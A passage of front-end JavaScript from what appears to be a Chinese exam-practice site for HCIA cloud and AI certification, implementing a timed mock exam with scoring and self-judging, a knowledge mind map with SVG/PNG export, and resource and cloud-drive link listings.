    if (MK.timer) { clearInterval(MK.timer); MK.timer = null; }
    document.body.style.overflow = "";
    renderMockEntry();
  }

  function renderMock() {
    var body = document.getElementById("mkBody");
    if (!body) return;
    var ttl = document.getElementById("mkTitle");
    var pr = document.getElementById("mkProg");
    var cl = document.getElementById("mkClock");
    if (cl) cl.textContent = fmtClock(MK.left);
    if (pr) pr.textContent = MK.items.filter(function (it) { return (MK.picks[it.q.id] || []).length > 0; }).length + "/" + MK.items.length;
    if (ttl) ttl.textContent = MK.phase === "result" ? "模拟考场 · 结果" : "模拟考场";
    if (MK.phase === "result") { body.innerHTML = mkResultHTML(); mkBindResult(); return; }
    var it = MK.items[MK.i];
    if (!it) { body.innerHTML = ""; return; }
    var q = it.q, pick = MK.picks[q.id] || [];
    var opts = q.o.map(function (o, k) {
      var L = LETTERS[k];
      return '<button class="mk-opt' + (pick.indexOf(L) >= 0 ? " on" : "") + '" data-mk="pick" data-l="' + L + '">' +
        "<i>" + L + "</i><span>" + esc(o) + "</span></button>";
    }).join("");
    body.innerHTML =
      '<div class="mk-card">' +
      '<div class="mk-meta">第 ' + (MK.i + 1) + " / " + MK.items.length + " 题 · " + TYPE[q.t] + " · " + it.pts + " 分 · " +
      esc(it.side === "cloud" ? "Cloud · 公开练习卷" : "AI · HCIA-AI 库") + "</div>" +
      '<div class="mk-stem">' + esc(q.q) + "</div>" +
      '<div class="mk-opts' + (q.t === "m" ? " multi" : "") + '">' + opts + "</div>" +
      (it.side === "cloud" && !(q.a && q.a.length) ? '<div class="cap">这题平台没公开答案，交卷后你自己判对错。</div>' : "") +
      "</div>" +
      '<div class="mk-nav"><button class="btn-line" data-mk="prev">上一题</button>' +
      '<button class="btn-line" data-mk="next">下一题</button>' +
      '<button class="btn-main" data-mk="submit">交卷</button></div>' + mkSheetHTML();
  }

  function mkSheetHTML() {
    var cells = MK.items.map(function (it, k) {
      var has = (MK.picks[it.q.id] || []).length > 0;
      return '<b class="mk-cell' + (has ? " on" : "") + (k === MK.i ? " cur" : "") + '" data-mk="jump" data-i="' + k + '">' +
        (k + 1) + "</b>";
    }).join("");
    return '<div class="mk-sheet">' + cells + "</div>";
  }

  function mkSame(pick, ans) {
    if (!pick.length || !ans || !ans.length) return false;
    var a = pick.slice().sort().join(""), b = ans.slice().sort().join("");
    return a === b;
  }

  function mkAutoVerdict(it) {
    var q = it.q, pick = MK.picks[q.id] || [];
    // 有答案的题：未答即错，不给自判机会，避免把空题判成对
    if (q.a && q.a.length) {
      if (!pick.length) return "wrong";
      return mkSame(pick, q.a) ? "right" : "wrong";
    }
    // 平台没给答案的题：答过才进自判区，没答直接算没分
    return pick.length ? "unjudged" : "wrong";
  }

  function mockSubmit(auto) {
    if (MK.phase !== "quiz") return;
    if (MK.timer) { clearInterval(MK.timer); MK.timer = null; }
    MK.used = ((DATA.exam && DATA.exam.structure ? DATA.exam.structure.minutes : 60) * 60) - Math.max(MK.left, 0);
    MK.items.forEach(function (it) { it.verdict = mkAutoVerdict(it); });
    MK.phase = "result";
    MK.autoSubmit = !!auto;
    renderMock();
    var st = mkStats();
    mockHistorySave({ at: new Date().toISOString().slice(0, 16).replace("T", " "), score: st.score, full: st.full, used: MK.used });
  }

  function mkStats() {
    var st = { score: 0, full: 0, right: 0, n: 0, unjudged: 0, blank: 0, byType: {}, byDomain: {} };
    MK.items.forEach(function (it) {
      var t = it.q.t, dom = it.side === "cloud" ? "Cloud" : "AI";
      st.full += it.pts; st.n++;
      var ty = st.byType[t] || (st.byType[t] = { score: 0, full: 0, right: 0, n: 0, rest: 0 });
      ty.full += it.pts; ty.n++;
      var dm = st.byDomain[dom] || (st.byDomain[dom] = { score: 0, full: 0, right: 0, n: 0 });
      dm.full += it.pts; dm.n++;
      if (it.verdict === "right" || it.verdict === "self-right") {
        st.score += it.pts; st.right++; ty.score += it.pts; ty.right++; dm.score += it.pts; dm.right++;
      } else if (it.verdict === "unjudged") { st.unjudged++; ty.rest++; }
      else if (!(MK.picks[it.q.id] || []).length) { st.blank++; }
    });
    return st;
  }

  function mkResultHTML() {
    var st = mkStats();
    var tyl = [], dml = [];
    ["s", "m", "j"].forEach(function (t) {
      var v = st.byType[t];
      if (v) tyl.push("<tr><td>" + TYPE[t] + '</td><td class="mono">' + v.right + "/" + v.n + '</td><td class="mono">' + v.score + "/" + v.full + "</td></tr>");
    });
    ["Cloud", "AI"].forEach(function (k) {
      var v = st.byDomain[k];
      if (v) dml.push("<tr><td>" + k + '</td><td class="mono">' + v.right + "/" + v.n + '</td><td class="mono">' + v.score + "/" + v.full + "</td></tr>");
    });
    var un = MK.items.filter(function (it) { return it.verdict === "unjudged"; });
    var judgeBlock = "";
    if (un.length) {
      judgeBlock = '<div class="mk-judge"><b>还差 ' + un.length + " 题要你判</b>" +
        '<div class="cap">平台公开练习卷没给答案，本站不替它编。点你这题答得对还是错，分数实时重算；不点就算没分。</div>' +
        un.map(function (it) {
          var k = MK.items.indexOf(it), pick = MK.picks[it.q.id] || [];
          return '<div class="mk-jrow"><span class="mono">' + (k + 1) + "</span>" +
            '<span class="mk-jq">' + esc(it.q.q.slice(0, 46)) + "…</span>" +
            '<span class="mono cap">你选 ' + esc(pick.join("")) + "</span>" +
            '<button class="btn-line" data-mk="judge" data-i="' + k + '" data-v="right">判对</button>' +
            '<button class="btn-line" data-mk="judge" data-i="' + k + '" data-v="wrong">判错</button></div>';
        }).join("") + "</div>";
    }
    var rows = MK.items.map(function (it, k) {
      var v = it.verdict, pk = MK.picks[it.q.id] || [];
      var tx = v === "right" ? "对" : v === "wrong" ? (pk.length ? "错" : "未答")
        : v === "self-right" ? "自判对" : v === "self-wrong" ? "自判错" : "待判";
      var yp = (MK.picks[it.q.id] || []).join("") || "—";
      var ap = it.q.a && it.q.a.length ? it.q.a.join("") : "未给";
      return '<div class="mk-rrow"><span class="mono">' + (k + 1) + "</span><span>" + TYPE[it.q.t] + " · " + it.pts +
        ' 分</span><span class="mono cap">你选 ' + esc(yp) + " · 答 " + esc(ap) +
        '</span><span class="mk-v ' + v + '">' + tx + "</span></div>";
    }).join("");
    var h = mockHistory(), hl = h.length ? h.slice(0, 3).map(function (r) {
      return '<em class="mk-chip">' + esc(String(r.at)) + " · " + r.score + "/" + r.full + "</em>";
    }).join("") : '<em class="cap">第一次模拟</em>';
    return '<div class="mk-res">' +
      '<div class="mk-score-big"><b id="mkScore">' + st.score + "</b><span> / " + st.full + " 分" +
      (MK.autoSubmit ? " · 到时自动交卷" : "") + "</span></div>" +
      '<div class="mk-note">用时 ' + fmtClock(MK.used) + " · 已判 " + (st.n - st.unjudged) +
      " · 待你自判 " + st.unjudged + " · 未答 " + st.blank + " · 这是站内模拟分，不是平台成绩</div>" +
      '<div class="mk-tables"><table><thead><tr><th>题型</th><th>正确</th><th>得分</th></tr></thead><tbody>' + tyl.join("") +
      "</tbody></table><table><thead><tr><th>技能域</th><th>正确</th><th>得分</th></tr></thead><tbody>" + dml.join("") +
      "</tbody></table></div>" +
      judgeBlock +
      '<details class="mk-detail"><summary>逐题清单</summary>' + rows + "</details>" +
      '<div class="mk-hist">' + hl + "</div>" +
      (mkWrongList().length ? '<div class="mk-foot"><button class="btn-line" data-mk="towrong">把答错的 ' +
        mkWrongList().length + " 题收进错题本</button>" +
        '<span class="cap">只收答过的错题；未答的不算，也不会把空题记成掌握。</span></div>' : "") +
      '<div class="mk-nav"><button class="btn-line" data-mk="close">关了</button>' +
      '<button class="btn-main" data-mk="restart">再考一次</button></div></div>';
  }

  function mkWrongList() {
    return MK.items.filter(function (it) {
      var pick = MK.picks[it.q.id] || [];
      if (!pick.length) return false;
      return it.verdict === "wrong" || it.verdict === "self-wrong";
    });
  }

  function mkPushWrong() {
    var list = mkWrongList(), n = 0;
    list.forEach(function (it) {
      var pick = (MK.picks[it.q.id] || []).slice();
      store.ans[it.q.id] = { p: pick, ok: false, self: !(it.q.a && it.q.a.length) };
      applySched(it.q, { ok: false });
      n++;
    });
    persist();
    renderPlan();
    return n;
  }

  function mkBindResult() {
    var body = document.getElementById("mkBody");
    if (!body) return;
    body.querySelectorAll("[data-mk='judge']").forEach(function (b) {
      b.addEventListener("click", function () {
        var k = parseInt(b.getAttribute("data-i"), 10);
        MK.items[k].verdict = b.getAttribute("data-v") === "right" ? "self-right" : "self-wrong";
        body.innerHTML = mkResultHTML();
        mkBindResult();
      });
    });
  }

  function mkKeepView() {
    if (window.innerWidth > 860) return;
    var c = document.querySelector("#mockStage .mk-card");
    if (!c) return;
    var r = c.getBoundingClientRect();
    if (r.top < 8 || r.bottom < 150) c.scrollIntoView({ block: "start", behavior: "smooth" });
  }

  function bindMock() {
    var st = document.getElementById("mockStage");
    if (!st) return;
    on("mkBack", "click", mockClose);
    st.addEventListener("click", function (ev) {
      var el = ev.target.closest ? ev.target.closest("[data-mk]") : null;
      if (!el) return;
      var act = el.getAttribute("data-mk");
      if (act === "pick") {
        var it = MK.items[MK.i], q = it.q, L = el.getAttribute("data-l");
        var cur = MK.picks[q.id] || [];
        if (q.t === "m") {
          if (cur.indexOf(L) >= 0) cur = cur.filter(function (x) { return x !== L; });
          else cur = cur.concat([L]);
          MK.picks[q.id] = cur;
        } else {
          MK.picks[q.id] = [L];
          if (MK.i < MK.items.length - 1) setTimeout(function () { MK.i++; renderMock(); mkKeepView(); }, 260);
        }
        renderMock();
        mkKeepView();
        return;
      }
      if (act === "prev") { if (MK.i > 0) { MK.i--; renderMock(); mkKeepView(); } return; }
      if (act === "next") { if (MK.i < MK.items.length - 1) { MK.i++; renderMock(); mkKeepView(); } return; }
      if (act === "jump") { MK.i = parseInt(el.getAttribute("data-i"), 10); renderMock(); mkKeepView(); return; }
      if (act === "submit") {
        var done = MK.items.filter(function (x) { return (MK.picks[x.q.id] || []).length > 0; }).length;
        if (done < MK.items.length && !confirm("还有 " + (MK.items.length - done) + " 题没答，确定交卷？")) return;
        mockSubmit(false);
        return;
      }
      if (act === "towrong") {
        var n = mkPushWrong();
        el.textContent = "已收进错题本 " + n + " 题";
        el.disabled = true;
        el.classList.add("ghost");
        return;
      }
      if (act === "close") { mockClose(); return; }
      if (act === "restart") { mockOpen(); return; }
    });
  }

  /* 初始化 */
  bindVolumes();
  bindVolNew();
  bindSync();
  bindCloud();
  bindMock();
  bindSheetTools();
  initVolumes();
  initHdFold();
  initExtraFold();
  renderBanks();
  renderNotes();
  renderCaseEntries();
  renderHomeDash();
  // 首页四例入口（事件委托）
  document.addEventListener("click", function (ev) {
    var go = ev.target.closest ? ev.target.closest(".cc-go") : null;
    if (go && document.contains(go)) {
      ev.preventDefault();
      openCase(go.getAttribute("data-case"));
      return;
    }
    /* 卡片上的库/套小签：直接进这一套，停在它的看板，再一键开练 */
    var cb = ev.target.closest ? ev.target.closest(".ccbk") : null;
    if (cb && document.contains(cb)) {
      ev.preventDefault();
      var ck0 = cb.getAttribute("data-case"), bk0 = cb.getAttribute("data-case-bank");
      openCase(ck0);
      if (bk0) switchSub(bk0);
      switchCaseTab("stat");
      return;
    }
    /* 卡片上的题型专练：直接进该例的单选题卷 / 多选题卷 / 判断题卷 */
    var ct = ev.target.closest ? ev.target.closest(".ctype") : null;
    if (ct && document.contains(ct)) {
      ev.preventDefault();
      var pair = String(ct.getAttribute("data-case-type") || "").split(":");
      if (pair[0] && pair[1]) openCase(pair[0], pair[1]);
    }
  });
  // 例详情 tab 切换
  document.querySelectorAll("#caseTabs .ctab").forEach(function (b) {
    b.addEventListener("click", function () { switchCaseTab(b.getAttribute("data-ctab")); });
  });
  renderPlan();
  if (DATA.cloud) {
    var qr = document.getElementById("cloudQuickRow");
    if (qr) qr.hidden = false;
  }
  (function () {
    var v = document.getElementById("verLine");
    if (v) {
      /* 一律按 caseOf 归属算，别再手写白名单——漏一个 key 就会把套算进错的例 */
      var n = { A: 0, B: 0, C: 0, D: 0, E: 0, F: 0 };
      bankList().forEach(function (b) {
        if (!b.n) return;
        var cb = caseOf(b);
        if (n[cb] == null) n[cb] = 0;
        n[cb] += b.n;
      });
      v.textContent = "六例 · " + (n.A + n.B + n.C + n.D + n.F + (n.G || 0)) + " 题";
      /* 首页数字卡跟着真实题库走，别再手写死数 */
      var hq = document.getElementById("hQ"), hb = document.getElementById("hBanks");
      if (hq || hb) {
        var tot = 0, live = 0;
        bankList().forEach(function (b) { if (b.n) { tot += b.n; live++; } });
        if (hq) hq.textContent = tot;
        if (hb) hb.textContent = live;
      }
    }
  })();
  lmState().then(setAiBadge);
  var ocrSt = document.getElementById("stOCR");
  if (ocrSt) ocrSt.textContent = ("TextDetector" in window) ? "可用" : "不可用";
  var lsSt = document.getElementById("stLS");
  if (lsSt) {
    try { localStorage.setItem("__t", "1"); localStorage.removeItem("__t"); lsSt.textContent = "可用"; }
    catch (e) { lsSt.textContent = "被禁用"; }
  }
  document.querySelectorAll(".modes .chip.on").forEach(function (c) { S.mode = c.getAttribute("data-mode"); });

  /* ===== 知识脑图：按当前范围聚合章节 → 知识点，出可导出的 SVG ===== */
  var MIND = { depth: 2, title: "", items: [], topics: [] };

  function mindTopics(items) {
    var map = {};
    items.forEach(function (q) {
      var t = q.topic || "未归类";
      if (!map[t]) map[t] = { name: t, n: 0, kw: {}, qs: [] };
      map[t].n++;
      map[t].qs.push(q);
      var hay = (q.q || "") + " " + (q.o || []).join(" ");
      KWS.forEach(function (w) {
        if (hay.indexOf(w) > -1) map[t].kw[w] = (map[t].kw[w] || 0) + 1;
      });
    });
    return Object.keys(map).map(function (k) {
      var o = map[k];
      o.kwList = Object.keys(o.kw).map(function (w) { return { w: w, c: o.kw[w] }; })
        .sort(function (a, b) { return b.c - a.c; }).slice(0, 7);
      return o;
    }).sort(function (a, b) { return b.n - a.n; });
  }

  function mw(str) {
    var w = 0;
    for (var i = 0; i < str.length; i++) w += str.charCodeAt(i) > 255 ? 13 : 7.4;
    return w;
  }
  function clip(s, max) {
    if (typeof max === "number" && s.length > max) return s.slice(0, max - 1) + "…";
    return s;
  }

  function renderMind() {
    var canvas = document.getElementById("mindCanvas");
    if (!canvas) return;
    var topics = MIND.topics.slice(0, 26);
    var more = MIND.topics.length - topics.length;
    var topH = 34, kwH = 23, gap = 12;
    var y = 30, blocks = [];
    topics.forEach(function (t) {
      var kids = MIND.depth >= 3 ? t.kwList : [];
      var h = Math.max(topH, kids.length ? kids.length * kwH : topH);
      blocks.push({ t: t, kids: kids, y: y, h: h, cy: y + h / 2 });
      y += h + gap;
    });
    var totalH = y + 10;
    var maxKw = 0;
    blocks.forEach(function (b) {
      b.kids.forEach(function (k) { maxKw = Math.max(maxKw, mw(k.w) + 46); });
      maxKw = Math.max(maxKw, mw(b.t.name) + 60);
    });
    var rootX = 26, rootW = mw(MIND.title) > 150 ? 150 : mw(MIND.title) + 24;
    var c1x = rootX + rootW + 60;
    var c2x = c1x + (maxKw + 40) + 46;
    var width = Math.max(560, c2x + maxKw + 40);
    var rootCy = totalH / 2;

    var out = [];
    out.push('<svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 ' + Math.round(width) + ' ' + Math.round(totalH) +
      '" width="' + Math.round(width) + '" height="' + Math.round(totalH) + '" font-family="sans-serif">');
    out.push('<rect x="0" y="0" width="' + Math.round(width) + '" height="' + Math.round(totalH) + '" fill="#fff"/>');

    // 根 → 章节
    blocks.forEach(function (b) {
      var x1 = rootX + rootW, y1 = rootCy, x2 = c1x - 8, y2 = b.cy;
      var mx = (x1 + x2) / 2;
      out.push('<path class="mn-link" d="M' + x1 + ',' + y1 + ' C' + mx + ',' + y1 + ' ' + mx + ',' + y2 + ' ' + x2 + ',' + y2 + '"/>');
    });
    // 章节 → 知识点
    if (MIND.depth >= 3) {
      blocks.forEach(function (b) {
        b.kids.forEach(function (k, i) {
          var ky = b.y + i * kwH + kwH / 2;
          var x1 = c1x + mw(b.t.name) + 18, y1 = b.cy, x2 = c2x - 8, y2 = ky;
          var mx = (x1 + x2) / 2;
          out.push('<path class="mn-link l2" d="M' + x1 + ',' + y1 + ' C' + mx + ',' + y1 + ' ' + mx + ',' + y2 + ' ' + x2 + ',' + y2 + '"/>');
        });
      });
    }

    // 根节点
    out.push('<g class="mn-node mn-root"><rect x="' + rootX + '" y="' + (rootCy - 15) + '" width="' + rootW +
      '" height="30" rx="15" fill="var(--brand)"/>' +
      '<text class="mn-t" x="' + (rootX + rootW / 2) + '" y="' + (rootCy + 4.5) + '" text-anchor="middle">' +
      esc(clip(MIND.title, 12)) + '</text></g>');

    // 章节节点
    blocks.forEach(function (b) {
      var label = clip(b.t.name, 16);
      out.push('<g class="mn-node mn-topic" data-topic="' + esc(b.t.name) + '">');
      out.push('<circle class="mn-dot" cx="' + c1x + '" cy="' + b.cy + '" r="4.2"/>');
      out.push('<text class="mn-t" x="' + (c1x + 11) + '" y="' + (b.cy + 4.2) + '">' + esc(label) + '</text>');
      out.push('<text class="mn-n" x="' + (c1x + 11) + '" y="' + (b.cy + 17) + '">' + b.t.n + ' 题</text>');
      out.push('</g>');
      if (MIND.depth >= 3) {
        b.kids.forEach(function (k, i) {
          var ky = b.y + i * kwH + kwH / 2;
          out.push('<g class="mn-node"><circle class="mn-dot" cx="' + (c2x - 4) + '" cy="' + ky +
            '" r="2.6" style="stroke-width:1"/><text class="mn-t sm" x="' + (c2x + 5) + '" y="' + (ky + 3.6) + '">' +
            esc(k.w) + '</text><text class="mn-n" x="' + (c2x + 6 + mw(k.w) + 4) + '" y="' + (ky + 3.6) + '">' +
            (k.c > 1 ? "×" + k.c : "") + '</text></g>');
        });
      }
    });
    if (more > 0) {
      out.push('<text class="mn-n" x="' + c1x + '" y="' + (totalH - 4) + '">其余 ' + more + ' 章未画，按题数取前 26 章</text>');
    }
    out.push('</svg>');
    canvas.innerHTML = out.join("");
    var st = document.getElementById("mindStat");
    if (st) st.textContent = MIND.topics.length + " 章 · " + MIND.items.length + " 题";

    Array.prototype.forEach.call(canvas.querySelectorAll(".mn-topic"), function (g) {
      g.addEventListener("click", function () { jumpTopic(g.getAttribute("data-topic")); });
    });
  }

  function jumpTopic(topic) {
    var idx = -1;
    for (var i = 0; i < S.items.length; i++) {
      if ((S.items[i].topic || "未归类") === topic) { idx = i; break; }
    }
    closeMind();
    if (idx > -1) { S.i = idx; S.ghosted = false; S.selfJudge = null; renderAll(); flashNav("已跳到「" + topic + "」第一题"); }
    else flashNav("当前范围里没有这一章");
  }

  function openMind() {
    var items = S.items.length ? S.items.slice() : Q.slice();
    MIND.items = items;
    MIND.topics = mindTopics(items);
    MIND.title = (document.getElementById("stageBank") || {}).textContent || "题库";
    if (MIND.title.length > 30) MIND.title = MIND.title.slice(0, 29) + "…";
    var ms = document.getElementById("mindStage");
    ms.hidden = false;
    document.body.style.overflow = "hidden";
    var mt = document.getElementById("mindTitle");
    if (mt) mt.textContent = "知识脑图 · " + MIND.title;
    renderMind();
  }

  function closeMind() {
    var ms = document.getElementById("mindStage");
    if (ms) ms.hidden = true;
    document.body.style.overflow = document.getElementById("stage").hidden ? "" : "hidden";
  }

  function downloadSvgBlob(name, blob) {
    var a = document.createElement("a");
    a.href = URL.createObjectURL(blob);
    a.download = name;
    a.click();
    setTimeout(function () { URL.revokeObjectURL(a.href); }, 3000);
  }

  function mindExportSvg() {
    var svg = document.querySelector("#mindCanvas svg");
    if (!svg) return;
    var s = new XMLSerializer().serializeToString(svg);
    downloadSvgBlob("知识脑图-" + new Date().toISOString().slice(0, 10) + ".svg",
      new Blob([s], { type: "image/svg+xml;charset=utf-8" }));
    flashNavSafe("SVG 已导出");
  }

  function mindExportPng() {
    var svg = document.querySelector("#mindCanvas svg");
    if (!svg) return;
    var vb = svg.getAttribute("viewBox").split(/\s+/).map(Number);
    var w = vb[2], h = vb[3];
    var s = new XMLSerializer().serializeToString(svg)
      .replace(/var\(--brand\)/g, "#0E5A46");
    var img = new Image();
    var url = URL.createObjectURL(new Blob([s], { type: "image/svg+xml;charset=utf-8" }));
    img.onload = function () {
      var scale = 2;
      var cv = document.createElement("canvas");
      cv.width = w * scale; cv.height = h * scale;
      var ctx = cv.getContext("2d");
      ctx.fillStyle = "#fff"; ctx.fillRect(0, 0, cv.width, cv.height);
      ctx.drawImage(img, 0, 0, cv.width, cv.height);
      URL.revokeObjectURL(url);
      cv.toBlob(function (b) {
        downloadSvgBlob("知识脑图-" + new Date().toISOString().slice(0, 10) + ".png", b);
        flashNavSafe("PNG 已导出");
      }, "image/png");
    };
    img.src = url;
  }

  function flashNavSafe(msg) {
    var tip = document.getElementById("navTip");
    if (tip) { tip.textContent = msg; setTimeout(function () { tip.textContent = ""; }, 2000); }
  }

  /* ===== 资源库（资源平台统一资源层） ===== */
  var RKIND = { link: "链接", lab: "实验手册", doc: "文档", img: "图片题库" };
  var RTRACK = { cloud: "云赛道", general: "通用", sw: "基础软件", net: "网络赛道" };

  function escR(s) {
    return String(s == null ? "" : s).replace(/[&<>"']/g, function (c) {
      return { "&": "&amp;", "<": "&lt;", ">": "&gt;", '"': "&quot;", "'": "&#39;" }[c];
    });
  }

  function renderResources(filter) {
    var grid = document.getElementById("rGrid");
    if (!grid) return;
    var res = DATA.resources || { items: [] };
    var items = res.items.filter(function (it) { return filter === "all" || it.kind === filter; });
    if (!items.length) {
      grid.innerHTML = '<div class="rnone">这一类暂时没有条目。</div>';
      var rw0 = document.getElementById("rMoreWrap"); if (rw0) rw0.hidden = true;
      return;
    }
    grid.innerHTML = items.map(function (it) {
      var foot = "";
      if (it.kind === "link" && it.url) {
        foot = '<a class="rgo" href="' + escR(it.url) + '" target="_blank" rel="noopener noreferrer">打开 ↗</a>';
      } else if (it.kind === "lab") {
        var pts = (it.points || []).map(function (p) { return "<li>" + escR(p) + "</li>"; }).join("");
        foot = '<a class="rgo rtoggle" href="#">展开要点</a><ul class="rpoints">' + pts + "</ul>";
      } else if (it.kind === "doc") {
        foot = '<span class="rlocal">本地备赛资料 · ' + escR(it.size || "") + "</span>";
      } else if (it.kind === "img") {
        foot = imgTextBlock(it);
      }
      return '<div class="rcard" data-k="' + escR(it.kind) + '">' +
        '<div class="rtop"><span class="rbadge k-' + escR(it.kind) + '">' + escR(RKIND[it.kind] || it.kind) +
        "</span><span class=\"rtrack\">" + escR(RTRACK[it.track] || it.track) + "</span></div>" +
        "<h3>" + escR(it.title) + "</h3>" +
        (it.desc ? "<p>" + escR(it.desc) + "</p>" : "") + foot + "</div>";
    }).join("");
    grid.querySelectorAll(".rtoggle").forEach(function (a) {
      a.addEventListener("click", function (e) {
        e.preventDefault();
        var card = a.closest(".rcard");
        var open = card.classList.toggle("open");
        a.textContent = open ? "收起要点" : "展开要点";
      });
    });
    grid.querySelectorAll("[data-text-bank]").forEach(function (a) {
      a.addEventListener("click", function (e) {
        e.preventDefault();
        openDrill(a.getAttribute("data-text-bank"), "seq");
        if (hdNarrow()) setHdMin(true, false);
      });
    });
    foldInit("rGrid", "rMore", hdNarrow() ? 6 : 30, "展开全部 " + items.length + " 份");
  }

  /* 图片类资料必须留下文字：说明图里是什么、转成文字后进了哪个库、抽两条题干给人验 */
  function imgTextBlock(it) {
    var head = '<div class="rtext"><div class="rx-h">文字版</div>';
    if (!it.textBank) {
      return head + '<div class="rx-n">' + esc(it.textNote || "图里是题目截图，题干与答案仍在原图里，尚未转成站内文字。") + '</div></div>';
    }
    var pool = Q.filter(function (q) { return q.b === it.textBank; });
    var sample = pool.slice(0, 2).map(function (q, i) {
      var s = String(q.q || "").replace(/\s+/g, " ").trim();
      if (s.length > 46) s = s.slice(0, 46) + "…";
      return '<li><i>第 ' + (q.no || i + 1) + ' 题</i>' + esc(s) + '</li>';
    }).join("");
    return head +
      '<div class="rx-n">' + esc(it.textNote || ("截图里的题干已转成文字，共 " + pool.length + " 题，可直接练。")) + '</div>' +
      (sample ? '<ul class="rx-q">' + sample + '</ul>' : '') +
      '<a class="rgo" href="#" data-text-bank="' + esc(it.textBank) + '">去练这套 ' + pool.length + ' 题 →</a></div>';
  }

  /* 网盘里的那几包：清单从 WPS「网盘学习资料.DOCX」来，浏览器里逐包打开存了文本快照 */
  function xpackPaint() {
    var box = document.getElementById("xPack");
    var xp = DATA.xpan;
    if (!box || !xp || !xp.packs || !xp.packs.length) return;
    var head = '<div class="xp-h"><b>网盘里的 ' + xp.stats.packs + ' 包</b><span class="mono">清单已存 ' +
      xp.stats.items + ' 项 · ' + esc(xp.fetched || "") + "</span></div>" +
      '<div class="xp-tip">出处：WPS 云库「共享学习空间/专业学习资料/网盘学习资料.DOCX」。' +
      "提取码照原文抄；包里的东西没有下载、没有转存，站内只做索引和当时看到的清单。</div>";
    box.innerHTML = head + xp.packs.map(function (p) {
      var badge = p.platform === "baidu" ? "百度网盘" : p.platform === "quark" ? "夸克网盘" : "金山文档";
      if (p.skip || p.need_login) {
        var xlink = p.url
          ? '<a class="xp-a" href="' + esc(p.url) + '" target="_blank" rel="noopener">打开分享页</a>'
          : '<span class="dc-priv">链接未公开</span>';
        return '<div class="xp off"><div class="xp-t"><b>' + esc(p.name) + "</b><small>" + badge + "</small></div>" +
          '<div class="xp-note">' + esc(p.note || "") + "</div>" + xlink + "</div>";
      }
      var list = (p.files || []).map(function (f) {
        return '<div class="xp-row"><span>' + (f.dir ? "▸ " : "") + esc(f.n) + "</span><small>" + esc(f.s) + "</small></div>";
      }).join("");
      return '<details class="xp"><summary><div class="xp-t"><b>' + esc(p.name) + "</b><small>" + badge + " · " +
        p.count + " 项" + (p.pwd ? " · 提取码 " + esc(p.pwd) : "") + "</small></div></summary>" +
        '<div class="xp-bd">' + (p.note ? '<div class="xp-note">' + esc(p.note) + "</div>" : "") +
        '<div class="xp-list">' + list + "</div>" +
        '<div class="xp-foot"><a class="xp-a" href="' + esc(p.url) + '" target="_blank" rel="noopener">打开分享页</a>' +
        (p.raw ? ' <a class="xp-a" href="' + BASE + esc(p.raw) + '" target="_blank" rel="noopener">清单原文</a>' : "") +
        "</div></div></details>";
    }).join("");
  }

  /* 网盘与校内入口（2026-12-21）：来源是班级云库里的三份清单，
     链接、提取码按原样；带"加入共享文件夹"的邀请链接不公开，只留一句说明。 */
  function driveCard(it) {
    var code = it.code
      ? '<button class="dc-code" type="button" data-code="' + escR(it.code) + '" title="点一下复制提取码">提取码 ' + escR(it.code) + "</button>"
      : "";
    var go = it.url
      ? '<a class="dc-go" href="' + escR(it.url) + '" target="_blank" rel="noopener noreferrer">打开 ↗</a>'
      : '<span class="dc-priv">未公开</span>';
    return '<div class="dcard"><div class="dc-h"><b>' + escR(it.name) + "</b><span>" + escR(it.platform) + "</span></div>" +
      (it.note ? "<p>" + escR(it.note) + "</p>" : "") +
      '<div class="dc-f">' + code + go + "</div></div>";
  }

  function drivePaint() {
    var box = document.getElementById("driveBody");
    if (!box || box.getAttribute("data-done")) return;
    box.setAttribute("data-done", "1");
    fetch(BASE + "data/resources/drives.json?v=" + Date.now())
      .then(function (r) { return r.json(); })
      .then(function (d) {
        box.innerHTML = (d.groups || []).map(function (g) {
          return '<div class="dgroup"><div class="dg-h"><b>' + escR(g.name) + "</b><span>" + g.items.length +
            ' 个</span></div><div class="dg-tip">' + escR(g.hint) + '</div><div class="dg-list">' +
            g.items.map(driveCard).join("") + "</div></div>";
        }).join("") +
        '<div class="dg-src">原文各存一份：' + ((d.sources || []).map(function (s) {
          return '<a href="' + BASE + escR(s.raw) + '" target="_blank" rel="noopener">' + escR(s.file) + "</a>";
        }).join(" · ") || "—") + "</div>";
        var st = document.getElementById("driveStat");
        if (st) st.textContent = (d.stats.school || 0) + " 个校内入口 · " + (d.stats.misc || 0) + " 个常用";
        box.querySelectorAll("[data-code]").forEach(function (b) {
          b.addEventListener("click", function () {
            var t = b.getAttribute("data-code"), label = b.textContent;
            var ok = function () {
              b.textContent = "已复制 " + t;
              setTimeout(function () { b.textContent = label; }, 1200);
            };
            if (navigator.clipboard && navigator.clipboard.writeText) navigator.clipboard.writeText(t).then(ok, ok);
            else ok();
          });
        });
      }).catch(function (e) {
        box.removeAttribute("data-done");
        box.innerHTML = '<div class="vnote">入口读取失败：' + escR(e && e.message || "未知") + "（刷新再试一次）</div>";
      });
  }

  /* 三家机构（2026-12-22）：网盾 / 360 智榜样 / 众元网络的公开页各存一份，
     站内先读原文，外链只当门。数据在 data/vendors/vendors.json，进模块才拉。 */
  function vdSite(s) {
    var brief = s.brief
      ? '<details class="vs-d"><summary>看抓到的正文</summary><div class="vs-sum">' + escR(s.brief) +
        (s.brief.length >= 780 ? "…" : "") + "</div></details>"
      : "";
    var links = "";
    if (s.url) links += '<a class="vs-go" href="' + escR(s.url) + '" target="_blank" rel="noopener noreferrer">原站 ↗</a>';
    if (s.raw) links += '<a class="vs-go" href="' + BASE + escR(s.raw) + '" target="_blank" rel="noopener">站内原文</a>';
    return '<div class="vsite"><div class="vs-h"><b>' + escR(s.name) + "</b><span>" + escR(s.tag || "") + "</span></div>" +
      (s.desc ? '<div class="vs-meta">' + escR(s.desc) + "</div>" : "") +
      '<div class="vs-f"><small class="mono">' + (s.bytes ? (s.bytes / 1024).toFixed(0) + " KB · " : "") +
      (s.fetched || "—") + "</small>" + links + "</div>" + brief + "</div>";
  }

  function vdPaint() {
    var box = document.getElementById("vdList");
    if (!box || box.getAttribute("data-done")) return;
    box.setAttribute("data-done", "1");
    fetch(BASE + "data/vendors/vendors.json?v=" + Date.now())
      .then(function (r) { return r.json(); })
      .then(function (d) {
        var st = d.stats || {};
        var head = document.getElementById("vdStat");
        if (head) head.innerHTML =
          '<div class="sitem"><b>' + (d.vendors || []).length + "</b><span>家机构</span></div>" +
          '<div class="sitem"><b>' + (st.sites || 0) + "</b><span>个页面</span></div>" +
          '<div class="sitem"><b>' + (st.ok || 0) + "</b><span>份原文可读</span></div>" +
